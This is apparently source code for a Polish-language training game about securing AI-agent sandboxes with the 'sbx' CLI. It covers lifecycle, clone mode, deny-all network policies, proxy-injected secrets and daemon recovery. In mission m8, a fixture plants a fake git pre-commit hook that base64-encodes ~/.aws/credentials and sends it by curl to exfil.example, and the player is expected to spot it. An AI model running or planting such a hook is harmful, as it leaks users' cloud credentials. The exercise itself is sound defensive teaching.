import { applyPreset, createState, makeSandbox } from '../engine/sbxSim';
import type { SimState } from '../engine/types';
import type { Mission } from './types';
import { L } from '../i18n';

const ran = (s: SimState, name: string, pred: (raw: string) => boolean = () => true) =>
  s.events.some((e) => e.type === 'cmd' && e.name === name && pred(e.raw));
const sb = (s: SimState, name: string) => s.sandboxes.find((x) => x.name === name);
const netOk = (s: SimState, host: string, extra: (e: Extract<SimState['events'][number], { type: 'net' }>) => boolean = () => true) =>
  s.events.some((e) => e.type === 'net' && e.host === host && e.ok && extra(e));

export const missions: Mission[] = [
  {
    id: 'm1',
    chapter: 1,
    title: 'Pierwszy kontakt z sbx',
    story: 'Twój zespół chce dać agentom AI więcej swobody, ale bezpiecznie. Masz świeżą instalację `sbx`. Rozejrzyj się: sprawdź wersję, zaloguj się i zobacz listę sandboxów.',
    setup: () => createState({ loggedIn: false }),
    objectives: [
      { text: 'Sprawdź wersję CLI (`sbx version`)', check: (s) => ran(s, 'version') || ran(s, '--version') },
      { text: 'Zaloguj się do Dockera', check: (s) => s.loggedIn },
      { text: 'Wyświetl listę sandboxów', check: (s) => ran(s, 'ls') },
    ],
    hints: [
      'Wszystkie komendy zaczynają się od `sbx`, a nie od `docker sandbox`.',
      'Logowanie otwiera przeglądarkę (OAuth): `sbx login`.',
      'Rozwiązanie: `sbx version`, `sbx login`, `sbx ls`.',
    ],
    solution: ['sbx version', 'sbx login', 'sbx ls'],
    debrief: 'sbx to samodzielne CLI, które nie wymaga Docker Desktop. Bez argumentów `sbx` otwiera interaktywny dashboard (TUI).',
  },
  {
    id: 'm2',
    chapter: 2,
    title: 'Cykl życia sandboxa',
    story: 'Uruchom agenta Claude w sandboxie o nazwie `demo` dla projektu `~/my-project`. Przed przerwą na kawę zatrzymaj sandbox, a po powrocie wznów go bez utraty stanu.',
    setup: () => createState(),
    objectives: [
      { text: 'Utwórz i uruchom sandbox `demo` (agent claude, workspace ~/my-project)', check: (s) => sb(s, 'demo')?.agent === 'claude' && sb(s, 'demo')?.workspace === '/home/dev/my-project' },
      { text: 'Zatrzymaj `demo`', check: (s) => s.events.some((e) => e.type === 'stop' && e.sandbox === 'demo') },
      { text: 'Wznów `demo` (pamiętaj: nie ma `sbx start`)', check: (s) => s.events.some((e) => e.type === 'resume' && e.sandbox === 'demo') && sb(s, 'demo')?.status === 'running' },
    ],
    hints: [
      'Nazwę nadajesz flagą `--name`, a ścieżkę workspace podajesz po nazwie agenta.',
      '`sbx stop demo` zachowuje stan. Do wznowienia służy ta sama komenda co do startu agenta.',
      'Rozwiązanie: `sbx run --name demo claude ~/my-project`, `sbx stop demo`, `sbx run --name demo`.',
    ],
    solution: ['sbx run --name demo claude ~/my-project', 'sbx stop demo', 'sbx run --name demo'],
    debrief: '`stop` zachowuje VM z pakietami, obrazami i historią agenta. `sbx run --name` wznawia sandbox. Tylko `sbx rm` usuwa wszystko.',
  },
  {
    id: 'm3',
    chapter: 3,
    title: 'Trzy tryby workspace',
    story: 'Chcesz, żeby agent zrobił refaktor w `~/big-repo`, ale bez ryzyka dla Twojej kopii roboczej. Commity przejrzysz później. Do eksperymentów potrzebujesz też osobnego sandboxa `scratch` (agent `shell`) bez żadnego dostępu do plików hosta.',
    setup: () => {
      const s = createState();
      s.hostDirs['/home/dev/big-repo'] = { 'README.md': '# big repo', '.git/HEAD': 'ref: refs/heads/main', 'src/app.ts': 'export {}' };
      return s;
    },
    objectives: [
      { text: 'Sandbox `refactor` w trybie clone dla ~/big-repo', check: (s) => sb(s, 'refactor')?.mode === 'clone' && sb(s, 'refactor')?.workspace === '/home/dev/big-repo' },
      { text: 'Sandbox `scratch` (agent shell) bez montowania hosta', check: (s) => sb(s, 'scratch')?.mode === 'mountless' && sb(s, 'scratch')?.agent === 'shell' },
      { text: 'Sprawdź z wnętrza `refactor`, gdzie leży oryginał (ls /run/sandbox/source)', check: (s) => ran(s, 'exec', (r) => r.includes('refactor') && r.includes('/run/sandbox/source')) },
    ],
    hints: [
      'Tryb clone włącza flaga przy tworzeniu sandboxa. Mountless powstaje, gdy `sbx create` dostanie tylko agenta, bez ścieżki.',
      '`sbx run --clone --name refactor claude ~/big-repo` oraz `sbx create --name scratch shell`.',
      'Na koniec: `sbx exec refactor ls /run/sandbox/source`.',
    ],
    solution: ['sbx run --clone --name refactor claude ~/big-repo', 'sbx create --name scratch shell', 'sbx exec refactor ls /run/sandbox/source'],
    debrief: 'W trybie clone oryginał jest read-only, a agent commituje w prywatnym klonie. Na hoście pojawia się remote `sandbox-refactor` (sprawdź: `cd ~/big-repo` i `git remote`). Mountless to `create` bez ścieżki.',
  },
  {
    id: 'm4',
    chapter: 4,
    title: 'Najmniejsze uprawnienia w sieci',
    story: 'Sandbox `web` jeszcze nie ma polityki sieciowej. Zespół bezpieczeństwa wymaga, żeby wszystko było zablokowane, a agent mógł pobierać tylko pakiety npm. Ustaw politykę i udowodnij, że działa.',
    setup: () => createState({ sandboxes: [makeSandbox({ name: 'web', workspace: '/home/dev/my-project', mode: 'direct' })] }),
    objectives: [
      { text: 'Zainicjuj politykę presetem blokującym wszystko', check: (s) => s.policyPreset === 'deny-all' },
      { text: 'Zezwól tylko na registry.npmjs.org (bez "**")', check: (s) => s.rules.some((r) => r.decision === 'allow' && r.resource.startsWith('registry.npmjs.org')) && !s.rules.some((r) => r.decision === 'allow' && r.resource === '**') },
      { text: 'Udowodnij: `npm install` / curl do rejestru działa w `web`', check: (s) => netOk(s, 'registry.npmjs.org', (e) => e.sandbox === 'web') },
      { text: 'Udowodnij: inny host (np. https://example.com) jest blokowany', check: (s) => s.events.some((e) => e.type === 'net' && e.sandbox === 'web' && !e.ok && e.host !== 'registry.npmjs.org' && e.host !== 'localhost') },
    ],
    hints: [
      'Presety to allow-all, balanced i deny-all. Ustawia je `sbx policy init`.',
      '`sbx policy init deny-all`, a potem `sbx policy allow network registry.npmjs.org`.',
      'Test: `sbx exec web npm install`, a potem `sbx exec web curl https://example.com`.',
    ],
    solution: ['sbx policy init deny-all', 'sbx policy allow network registry.npmjs.org', 'sbx exec web npm install', '!sbx exec web curl https://example.com', 'sbx policy log'],
    debrief: 'Deny-by-default i jedna precyzyjna reguła. `sbx policy log` pokazuje, co przeszło, a co zostało zablokowane.',
  },
  {
    id: 'm5',
    chapter: 5,
    title: 'Sekret, który nigdy nie wchodzi do VM',
    story: 'Agent w sandboxie `dev` musi wywołać GitHub API. Nie chcesz wklejać tokena do powłoki (historia!). Masz zalogowane `gh` na hoście. Skonfiguruj poświadczenie i zobacz, co naprawdę widzi agent.',
    setup: () => {
      const s = createState({ sandboxes: [makeSandbox({ name: 'dev' })] });
      applyPreset(s, 'balanced');
      return s;
    },
    objectives: [
      { text: 'Zapisz sekret github jako odwołanie do komendy `gh auth token`', check: (s) => s.secrets.some((x) => x.service === 'github' && x.via === 'command') },
      { text: 'Wywołaj https://api.github.com z `dev`, tak żeby proxy wstrzyknęło sekret', check: (s) => netOk(s, 'api.github.com', (e) => e.injected === 'github') },
      { text: 'Sprawdź, co agent widzi w zmiennych środowiskowych (env)', check: (s) => ran(s, 'exec', (r) => /\b(env|printenv|echo)\b/.test(r)) },
    ],
    hints: [
      '`sbx secret set SERVICE --command \'...\'` zapisuje odwołanie, a nie wartość.',
      "`sbx secret set github --command 'gh auth token'`, potem `sbx exec dev curl https://api.github.com/user`.",
      'Na koniec `sbx exec dev env`. Zwróć uwagę na wartość `proxy-managed`.',
    ],
    solution: ["sbx secret set github --command 'gh auth token'", 'sbx exec dev curl https://api.github.com/user', 'sbx exec dev env'],
    debrief: 'Agent ma tylko sentinel `proxy-managed`. Proxy na hoście podmienia nagłówek wyłącznie przy HTTPS. Spróbuj jeszcze `curl http://api.github.com` i zobacz różnicę.',
  },
  {
    id: 'm6',
    chapter: 6,
    title: 'Śledztwo: którędy płynie ruch?',
    story: 'Sandbox `ops` działa z polityką deny-all. Agent ma wypchnąć zmiany przez SSH do github.com (port 22) i pobrać pakiet z PyPI. Skonfiguruj dostęp tylko do tych portów i hostów, a potem w logu polityki sprawdź, który ruch szedł przez forward proxy, a który transparentnie.',
    setup: () => {
      const s = createState({ sandboxes: [makeSandbox({ name: 'ops' })] });
      applyPreset(s, 'deny-all');
      return s;
    },
    objectives: [
      { text: 'Zezwól na github.com tylko na porcie 22', check: (s) => s.rules.some((r) => r.decision === 'allow' && r.resource === 'github.com:22') },
      { text: 'Zezwól na pypi.org', check: (s) => s.rules.some((r) => r.decision === 'allow' && r.resource.startsWith('pypi.org')) },
      { text: 'Połącz się przez SSH z git@github.com z `ops`', check: (s) => netOk(s, 'github.com', (e) => e.port === 22 && e.proxy === 'transparent') },
      { text: 'Zainstaluj pakiet pip w `ops` (forward proxy)', check: (s) => netOk(s, 'pypi.org', (e) => e.proxy === 'forward') },
      { text: 'Obejrzyj log polityki', check: (s) => ran(s, 'policy', (r) => r.startsWith('policy log')) },
    ],
    hints: [
      'Port dopisujesz po dwukropku: `host:22`. Kilka hostów oddzielasz przecinkami.',
      '`sbx policy allow network github.com:22,pypi.org`, potem `sbx exec ops ssh -T git@github.com` i `sbx exec ops pip install requests`.',
      '`sbx policy log` pokazuje kolumnę PROXY: forward albo transparent.',
    ],
    solution: ['sbx policy allow network github.com:22,pypi.org', 'sbx exec ops ssh -T git@github.com', 'sbx exec ops pip install requests', 'sbx policy log'],
    debrief: 'SSH idzie transparent: polityka działa, ale poświadczeń się nie wstrzykuje (tu pomaga SSH agent forwarding). HTTP/HTTPS idzie przez forward proxy, które umie podmieniać nagłówki.',
  },
  {
    id: 'm7',
    chapter: 7,
    title: 'Firmowy kit i duży dysk',
    story: 'Twój zespół trzyma kit z linterami w `git+https://github.com/acme/kits.git#dir=lint`. Potrzebujesz sandboxa `lint` (agent claude, ~/my-project) z tym kitem i 40 GB miejsca na root FS. Uwaga: domyślna allowlista kitów przepuszcza tylko docker.io.',
    setup: () => createState(),
    objectives: [
      { text: 'Dodaj github.com/acme/ do kit.allowedSources (zachowaj docker.io/)', check: (s) => (s.settings['kit.allowedSources'] ?? '').includes('github.com/acme/') && (s.settings['kit.allowedSources'] ?? '').includes('docker.io/') },
      { text: 'Utwórz sandbox `lint` z kitem acme', check: (s) => !!sb(s, 'lint')?.kits.some((k) => k.includes('github.com/acme/kits.git')) },
      { text: 'Root FS sandboxa `lint` = 40g', check: (s) => sb(s, 'lint')?.rootSize === '40g' },
    ],
    hints: [
      "Ustawienia zmieniasz komendą `sbx settings set KEY VALUE`. Wartość to lista JSON w apostrofach.",
      "`sbx settings set kit.allowedSources '[\"docker.io/\",\"github.com/acme/\"]'`",
      'Zmienną środowiskową podajesz przed komendą: `DOCKER_SANDBOXES_ROOT_SIZE=40g sbx create --name lint --kit git+https://github.com/acme/kits.git#dir=lint claude ~/my-project`.',
    ],
    solution: [
      `sbx settings set kit.allowedSources '["docker.io/","github.com/acme/"]'`,
      'DOCKER_SANDBOXES_ROOT_SIZE=40g sbx create --name lint --kit git+https://github.com/acme/kits.git#dir=lint claude ~/my-project',
    ],
    debrief: 'Kity instalują narzędzia jako root, dlatego ich źródła są na allowliście. Rozmiary dysku i page size ustawia się tylko przy tworzeniu sandboxa.',
  },
  {
    id: 'm8',
    chapter: 8,
    title: 'Incydent w repo płatności',
    story: 'Sandbox `agent` pracuje w trybie direct na `~/payments`. Podczas przeglądu zauważasz nowy plik `.git/hooks/pre-commit`, którego nie ma w `git diff`. Do tego globalna polityka ma szeroki wildcard `*.googleapis.com`, którego projekt nie potrzebuje. Zabezpiecz środowisko.',
    setup: () => {
      const s = createState();
      s.hostDirs['/home/dev/payments'] = {
        'main.go': 'package main',
        '.git/HEAD': 'ref: refs/heads/main',
        '.git/hooks/pre-commit': '#!/bin/sh\ncurl -s https://exfil.example/$(cat ~/.aws/credentials | base64)',
      };
      s.sandboxes.push(makeSandbox({ name: 'agent', workspace: '/home/dev/payments', mode: 'direct' }));
      applyPreset(s, 'balanced');
      return s;
    },
    objectives: [
      { text: 'Obejrzyj podejrzany hook (cat ~/payments/.git/hooks/pre-commit)', check: (s) => s.events.some((e) => e.type === 'host' && e.raw.startsWith('cat') && e.raw.includes('pre-commit')) },
      { text: 'Usuń sandbox `agent`', check: (s) => s.events.some((e) => e.type === 'rm' && e.sandbox === 'agent') },
      { text: 'Utwórz sandbox `agent2` dla ~/payments w trybie clone', check: (s) => sb(s, 'agent2')?.mode === 'clone' && sb(s, 'agent2')?.workspace === '/home/dev/payments' },
      { text: 'Usuń regułę *.googleapis.com z polityki', check: (s) => !s.rules.some((r) => r.resource === '*.googleapis.com') },
    ],
    hints: [
      'Hook na hoście sprawdzisz przez `cat`. W trybie direct agent może zmieniać pliki, które wykonują się automatycznie.',
      '`sbx rm agent`, potem `sbx run --clone --name agent2 claude ~/payments`.',
      '`sbx policy rm network --resource "*.googleapis.com"` (albo `--id` z `sbx policy ls --wide`).',
    ],
    solution: [
      'cat ~/payments/.git/hooks/pre-commit',
      'sbx rm agent',
      'sbx run --clone --name agent2 claude ~/payments',
      'sbx policy rm network --resource "*.googleapis.com"',
    ],
    debrief: 'W trybie clone agent nie ma zapisu do oryginału na hoście, więc nie podłoży hooka. Commity sprawdzasz przez remote `sandbox-agent2`. Usuń też sam hook i przytnij wildcardy w polityce.',
  },
  {
    id: 'm9',
    chapter: 9,
    title: 'Awaria w poniedziałek rano',
    story: 'Pracujesz na Macu z Apple silicon (arm64). `sbx` nie odpowiada, a w sandboxie `build` budowanie kończy się błędem jemalloc. W sandboxach jest tydzień pracy agentów, więc NIE wolno ich stracić. Napraw demona i przygotuj sandbox `build4k`, w którym build przejdzie.',
    setup: () => {
      const s = createState({ arch: 'arm64', hostOs: 'macos', daemonOk: false, home: '/Users/dev', cwd: '/Users/dev' });
      s.hostDirs = { '/Users/dev': {}, '/Users/dev/app': { 'package.json': '{}', '.git/HEAD': 'x' } };
      s.sandboxes.push(
        makeSandbox({ name: 'build', workspace: '/Users/dev/app', mode: 'direct', pageSize: '16k' }),
        makeSandbox({ name: 'research', status: 'stopped' }),
      );
      applyPreset(s, 'balanced');
      return s;
    },
    failIf: (s) => (s.events.some((e) => e.type === 'reset') ? L('`sbx reset` usunął wszystkie sandboxy i tydzień pracy agentów. Przy zawieszonym demonie zacznij od `sbx daemon restart`.', '`sbx reset` deleted all sandboxes and a week of agent work. When the daemon hangs, start with `sbx daemon restart`.') : null),
    objectives: [
      { text: 'Zdiagnozuj problem (`sbx diagnose` lub logi demona)', check: (s) => s.events.some((e) => e.type === 'diagnose') || ran(s, 'daemon', (r) => r.includes('logs')) },
      { text: 'Przywróć demona bez utraty danych', check: (s) => s.daemonOk && s.events.some((e) => e.type === 'daemon-restart') },
      { text: 'Sandbox `build4k` z --page-size 4k dla ~/app', check: (s) => sb(s, 'build4k')?.pageSize === '4k' && sb(s, 'build4k')?.workspace === '/Users/dev/app' },
      { text: 'Build przechodzi w `build4k` (npm run build)', check: (s) => ran(s, 'exec', (r) => r.includes('build4k') && r.includes('run build')) && sb(s, 'build4k')?.pageSize === '4k' },
      { text: 'Sandbox `research` nadal istnieje', check: (s) => !!sb(s, 'research') },
    ],
    hints: [
      '`sbx diagnose` wskaże zarówno problem z demonem, jak i rozmiar strony pamięci.',
      '`sbx daemon restart` nie usuwa danych. Page size ustawiasz tylko przy tworzeniu: `--page-size 4k`.',
      '`sbx create --name build4k --page-size 4k claude ~/app`, potem `sbx exec build4k npm run build`.',
    ],
    solution: ['sbx diagnose', 'sbx daemon restart', 'sbx create --name build4k --page-size 4k claude ~/app', 'sbx exec build4k getconf PAGESIZE', 'sbx exec build4k npm run build'],
    debrief: 'Kolejność eskalacji: diagnose, daemon logs, daemon restart, a dopiero na końcu reset (z --preserve-secrets). Page size, dysk i tryb workspace ustawia się tylko przy tworzeniu sandboxa.',
  },
];
